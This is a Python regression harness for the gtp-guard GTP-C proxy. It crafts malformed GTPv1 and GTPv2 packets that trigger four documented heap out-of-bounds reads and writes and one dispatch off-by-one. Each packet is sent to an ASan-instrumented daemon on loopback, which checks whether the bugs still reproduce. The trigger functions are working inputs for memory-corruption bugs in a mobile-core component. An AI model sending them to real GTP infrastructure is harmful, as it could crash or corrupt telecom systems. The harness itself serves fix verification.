#!/usr/bin/env python3
"""gtp-guard security regression harness (C-1..C-4, M-4).

One daemon per trigger: ASan abort_on_error kills the process on the first
report, so each trigger gets a fresh ASan+poison gtp-guard instance.

Topology (loopback, unprivileged):
  harness SGW socket   127.0.0.4:<ephemeral>  (source of trigger packets)
  proxy GTP-C ingress  127.0.0.2:2123         (gtpc-tunnel-endpoint)
  fake PGW             127.0.0.3:2123          (force-pgw-selection target)

Per trigger: start daemon -> liveness probe -> send trigger -> wait ->
verdict (daemon dead OR ASan report) -> stop -> collect ASan log.
"""
import glob
import os
import re
import signal
import socket
import struct
import subprocess
import sys
import time

BIN = "/opt/gtpguard/bin/gtp-guard"
CONF = "/opt/gtpguard/test/security/harness.conf"
ASAN_PREFIX = "/tmp/asan"
LOG = "/tmp/gtpguard.log"

PROXY = ("127.0.0.2", 2123)
PGW_BIND = ("127.0.0.5", 2123)  # fake PGW; .5 (proxy binds .2 ingress / .3 egress)
SGW_BIND = ("127.0.0.4", 0)  # ephemeral port; .4 is neither proxy (.2) nor pgw (.3)

# ---------------------------------------------------------------- encoders

def gtpv2_hdr(msg_type, sqn, teid=0, teid_present=False):
    flags = 0x40 | (0x08 if teid_present else 0x00)
    if teid_present:
        return (bytes([flags, msg_type]) + b"\x00\x00"
                + struct.pack("!I", teid) + struct.pack("!I", sqn)[:3] + b"\x00")
    return (bytes([flags, msg_type]) + b"\x00\x00"
            + struct.pack("!I", sqn)[:3] + b"\x00")

def gtpv1_hdr(msg_type, teid, sqn):
    # v1, S flag (sequence number present) -> 12-byte header
    return (bytes([0x22, msg_type]) + b"\x00\x00"
            + struct.pack("!I", teid) + struct.pack("!H", sqn) + b"\x00\x00")

def ie2(ie_type, body, length=None):
    """GTPv2 TLV: type(1) + length(2) + instance(1) + body."""
    if length is None:
        length = len(body)
    return bytes([ie_type]) + struct.pack("!H", length) + b"\x00" + body

def ie1_fixed(ie_type, body):
    """GTPv1 TV IE (type <0x80): fixed body, no length field."""
    return bytes([ie_type]) + body

def ie1_tlv(ie_type, body):
    """GTPv1 TLV IE (type >=0x80): type(1) + length(2) + body."""
    return bytes([ie_type]) + struct.pack("!H", len(body)) + body

def bcd_encode(digits):
    digits = digits.ljust(((len(digits) + 1) // 2) * 2, "F")
    return bytes(int(digits[i:i+2][::-1], 16) for i in range(0, len(digits), 2))

APN_LABELS_V2 = b"\x04test\x06mnc001\x06mcc262\x04gprs"  # NI extraction needs >=4 labels (gtp_apn_extract_ni)
APN_LABELS_V1 = b"\x04test"  # v1 copies ALL labels -> must match configured APN "test" exactly

def fteid_ipv4_body(teid, ipv4, iface=7):
    return bytes([0x40 | (iface & 0x3f)]) + struct.pack("!I", teid) + socket.inet_aton(ipv4)

def align8(pkt):
    """Append a filler IE so total length % 8 == 0 (ASan granule alignment
    of the poisoned tail). IE min size is 4 -> if need<4 pad by need+8."""
    need = (-len(pkt)) % 8
    if need:
        if need < 4:
            need += 8
        pkt = pkt + ie2(0xfe, b"P" * (need - 4))
    assert len(pkt) % 8 == 0
    return pkt

# ---------------------------------------------------------------- daemon

class Daemon:
    def __init__(self):
        self.proc = None

    def start(self):
        open(LOG, "wb").close()
        for f in glob.glob(ASAN_PREFIX + ".*"):
            os.unlink(f)
        env = dict(os.environ)
        env["ASAN_OPTIONS"] = f"abort_on_error=1:detect_leaks=0:log_path={ASAN_PREFIX}"
        env["GTP_GUARD_PID_FILE"] = "/tmp/gtp-guard.pid"
        logf = open(LOG, "ab")
        self.proc = subprocess.Popen(
            [BIN, "--dont-fork", "--log-console", "--log-detail", "-f", CONF],
            stdout=logf, stderr=logf, env=env)
        deadline = time.time() + 10
        while time.time() < deadline:
            if self.proc.poll() is not None:
                return False
            try:
                with open(LOG, "rb") as f:
                    if b"Vty start listening" in f.read():
                        return True
            except FileNotFoundError:
                pass
            time.sleep(0.1)
        return False

    def alive(self):
        return self.proc is not None and self.proc.poll() is None

    def stop(self):
        if self.proc and self.proc.poll() is None:
            self.proc.send_signal(signal.SIGTERM)
            try:
                self.proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                self.proc.kill()
                self.proc.wait()
        self.proc = None

def asan_text():
    out = b""
    for f in glob.glob(ASAN_PREFIX + ".*"):
        try:
            with open(f, "rb") as fh:
                out += fh.read()
        except OSError:
            pass
    return out

# ---------------------------------------------------------------- triggers

def trigger_c1(sgw, pgw):
    """C-1 (Critical): v2 Create-Session-Req whose ONLY F-TEID IE consists of
    the 4-byte header {type=87,len=9,instance=0} at datagram end. gtp_get_ie
    returns it; gtp_create_teid dereferences teid_grekey=cp+5 / ipv4=cp+9
    (past end, poisoned) -> ASan heap-buffer-overflow (read, then masq write).
    """
    base = (gtpv2_hdr(32, 0x0101) + ie2(1, bcd_encode("262420123456789"))
            + ie2(71, APN_LABELS_V2) + ie2(83, b"\x62\xf2\x20"))
    pkt = align8(base + b"\x57\x00\x09\x00")
    sgw.sendto(pkt, PROXY)
    return True

def trigger_c2(sgw, pgw):
    """C-2 (Critical): Create-Session-Req with a VALID top-level F-TEID (the
    handler's presence checks must pass) and a Bearer-Context IE (93) whose
    nested F-TEID {type=87,len=0,instance=0} is the LAST 4 bytes of the
    datagram. gtp_foreach_ie's loop check passes (cp+4<=end); gtp_append_gtpu
    dereferences ie_buffer+5/+9 past end -> ASan heap-buffer-overflow.
    Padding goes BEFORE the bearer context so the OOB lands past end."""
    base = (gtpv2_hdr(32, 0x0102) + ie2(1, bcd_encode("262420123456789"))
            + ie2(71, APN_LABELS_V2) + ie2(83, b"\x62\xf2\x20")
            + ie2(87, fteid_ipv4_body(0x44444444, "127.0.0.4")))
    bc = b"\x5d\x00\x04\x00" + b"\x57\x00\x00\x00"
    pkt = align8(base) + bc
    sgw.sendto(pkt, PROXY)
    return True

def v1_find_teid_body(data, ie_type):
    """Walk GTPv1 IEs from offset 12 (12-byte header) and return the body
    bytes of the first IE with the given type, or None. TV IEs (<0x80) use
    the fixed-size table in gtp_utils.c; TLV IEs (>=0x80) are 3+len."""
    fixed = {1: 1, 2: 8, 3: 6, 4: 4, 5: 4, 8: 1, 9: 28, 11: 1, 12: 3,
             13: 1, 14: 1, 15: 1, 16: 4, 17: 4, 18: 5, 19: 1, 20: 1,
             21: 1, 22: 9, 23: 1, 24: 1, 25: 2, 26: 2, 27: 2, 28: 2,
             29: 1, 127: 4}
    cp = 12
    while cp < len(data):
        t = data[cp]
        if t == ie_type and t < 0x80:
            size = fixed.get(t, 0)
            if size and cp + 1 + size <= len(data):
                return data[cp + 1:cp + 1 + size]
            return None
        if t < 0x80:
            cp += 1 + fixed.get(t, 0)
        else:
            if cp + 3 > len(data):
                return None
            cp += 3 + struct.unpack("!H", data[cp + 1:cp + 3])[0]
    return None

def establish_v1_session(sgw, pgw):
    """Valid v1 Create-PDP-Context-Req; return the masq'd vTEID observed in
    the forwarded packet: the proxy rewrote the TEID-C IE (type 17) body to
    its own vTEID (gtp_teid_masq), so parse IE 17 from the forwarded copy.
    GSN addresses MUST be the SGW's (127.0.0.4): with the proxy ingress IP
    (127.0.0.2) gtp1_create_teid takes the restore branch, vteid lookup
    fails and the packet is dropped ('Error while xlat. ignoring')."""
    valid = (gtpv1_hdr(16, 0, 0x2001)
             + ie1_fixed(17, struct.pack("!I", 0x11111111))            # TEID-C (TV)
             + ie1_fixed(16, struct.pack("!I", 0x22222222))            # TEID-Data (TV)
             + ie1_tlv(133, socket.inet_aton("127.0.0.4"))              # GSN C = SGW addr
             + ie1_tlv(133, socket.inet_aton("127.0.0.4"))              # GSN U = SGW addr
             + ie1_fixed(2, bcd_encode("262420123456789"))              # IMSI (TV)
             + ie1_tlv(131, APN_LABELS_V1))                                # APN (TLV)
    sgw.sendto(valid, PROXY)
    pgw.settimeout(5)
    try:
        data, _ = pgw.recvfrom(4096)
    except socket.timeout:
        return None
    body = v1_find_teid_body(data, 17)
    if not body or len(body) < 4:
        return None
    return struct.unpack("!I", body[:4])[0]

def trigger_c3(sgw, pgw):
    """C-3 (Critical): v1 Update-PDP-Context-Req (header TEID = live vTEID)
    (no TEID-C IE) -> gtp1_gsn_address_masq writes 4 bytes at cp+3 = end+3.
    No valid GSN may precede it: masq writes into the FIRST match."""
    vteid = establish_v1_session(sgw, pgw)
    if vteid is None:
        return False
    pkt = gtpv1_hdr(18, vteid, 0x2002) + b"\x85"
    sgw.sendto(pkt, PROXY)
    return True

def trigger_c4(sgw, pgw):
    """C-4 (Critical): v1 Create-PDP-Context-Req with a lone GSN-Address
    type byte at datagram end. Handler passes its presence checks; xlat's
    gtp1_create_teid dereferences *f_teid->ipv4 at cp+3 (past end) ->
    ASan heap-buffer-overflow read (conditional OOB write via restore)."""
    pkt = (gtpv1_hdr(16, 0, 0x2003)
           + ie1_fixed(17, struct.pack("!I", 0x33333333))
           + ie1_fixed(2, bcd_encode("262420123456789"))
           + ie1_tlv(131, APN_LABELS_V1)
           + b"\x85")
    sgw.sendto(pkt, PROXY)
    return True

def trigger_m4(sgw, pgw):
    """M-4 (Medium): version=7 (flags top 3 bits) -> gtpc_msg_hdl[7] OOB
    read of the adjacent global (ASan redzone on globals)."""
    pkt = b"\xe0\x20\x00\x00" + b"\x00" * 8
    sgw.sendto(pkt, PROXY)
    return True

TRIGGERS = [
    ("C-1 OOB write truncated F-TEID (v2 CSR)", trigger_c1),
    ("C-2 OOB write nested F-TEID len=0 (v2 BC)", trigger_c2),
    ("C-3 OOB write truncated GSN masq (v1 Update-PDP)", trigger_c3),
    ("C-4 OOB read truncated GSN create_teid (v1 Create-PDP)", trigger_c4),
    ("M-4 version=7 dispatch off-by-one", trigger_m4),
]

# ---------------------------------------------------------------- main

def liveness_probe(sock):
    sock.sendto(gtpv2_hdr(1, 0x1234), PROXY)
    sock.settimeout(1.5)
    try:
        return len(sock.recvfrom(2048)[0]) > 0
    except socket.timeout:
        return False

def main():
    os.makedirs("/results", exist_ok=True)
    print("=== gtp-guard security regression harness (daemon per trigger) ===\n")
    summary = []

    for name, fn in TRIGGERS:
        d = Daemon()
        if not d.start():
            print(f"[{name}] FATAL: daemon failed to start")
            summary.append((name, "FATAL-start"))
            continue

        sgw = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sgw.bind(SGW_BIND)
        pgw = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        pgw.bind(PGW_BIND)

        if not liveness_probe(sgw):
            print(f"[{name}] FATAL: daemon not answering echo before trigger")
            d.stop()
            summary.append((name, "FATAL-probe"))
            continue

        time.sleep(0.2)
        sent = fn(sgw, pgw)
        time.sleep(1.0)

        asan = asan_text()
        crashed = not d.alive()
        asan_hit = b"heap-buffer-overflow" in asan or b"global-buffer-overflow" in asan
        reproduced = crashed or asan_hit
        d.stop()
        sgw.close()
        pgw.close()

        detail = []
        if crashed:
            detail.append("daemon aborted")
        if asan_hit:
            m = re.search(rb"(heap|global)-buffer-overflow[^\n]*", asan)
            if m:
                detail.append(m.group(0).decode(errors="replace")[:120])
        if not sent:
            detail.append("session setup failed (not reproduced)")
        status = "REPRODUCED" if (reproduced and sent) else "not reproduced"
        print(f"[{name}] {status}" + (f"  [{'; '.join(detail)}]" if detail else ""))
        summary.append((name, status))

        if reproduced and sent and asan:
            safe = re.sub(r"[^A-Za-z0-9._-]", "_", name)[:60]
            try:
                with open(f"/results/asan-{safe}.log", "wb") as f:
                    f.write(asan)
            except OSError:
                pass

    print("\n=== summary ===")
    for name, status in summary:
        print(f"  {status:>16}  {name}")

    # M-4 is expected NOT to fire: the adjacent static slot is zeroed at link
    # time (compiler merges the two gtpc_msg_hdl tables), so the NULL check
    # catches it -> "not reproduced" is the documented behavior, not a bug.
    # It only counts toward the verdict if it DOES fire (regression evidence).
    critical = [s for n, s in summary
                if not n.startswith("M-4")]
    m4 = [s for n, s in summary if n.startswith("M-4")]
    reproduced_n = sum(1 for s in critical if s == "REPRODUCED")
    total = len(critical)
    print(f"\n{reproduced_n}/{total} critical findings reproduced"
          + (f"; M-4: {m4[0]}" if m4 else ""))
    print("verdict: VULNERABLE (pre-fix expectation)"
          if reproduced_n == total
          else f"verdict: appears PATCHED or partial ({total - reproduced_n} not reproduced)")
    sys.exit(0 if reproduced_n == total else 1)

if __name__ == "__main__":
    main()
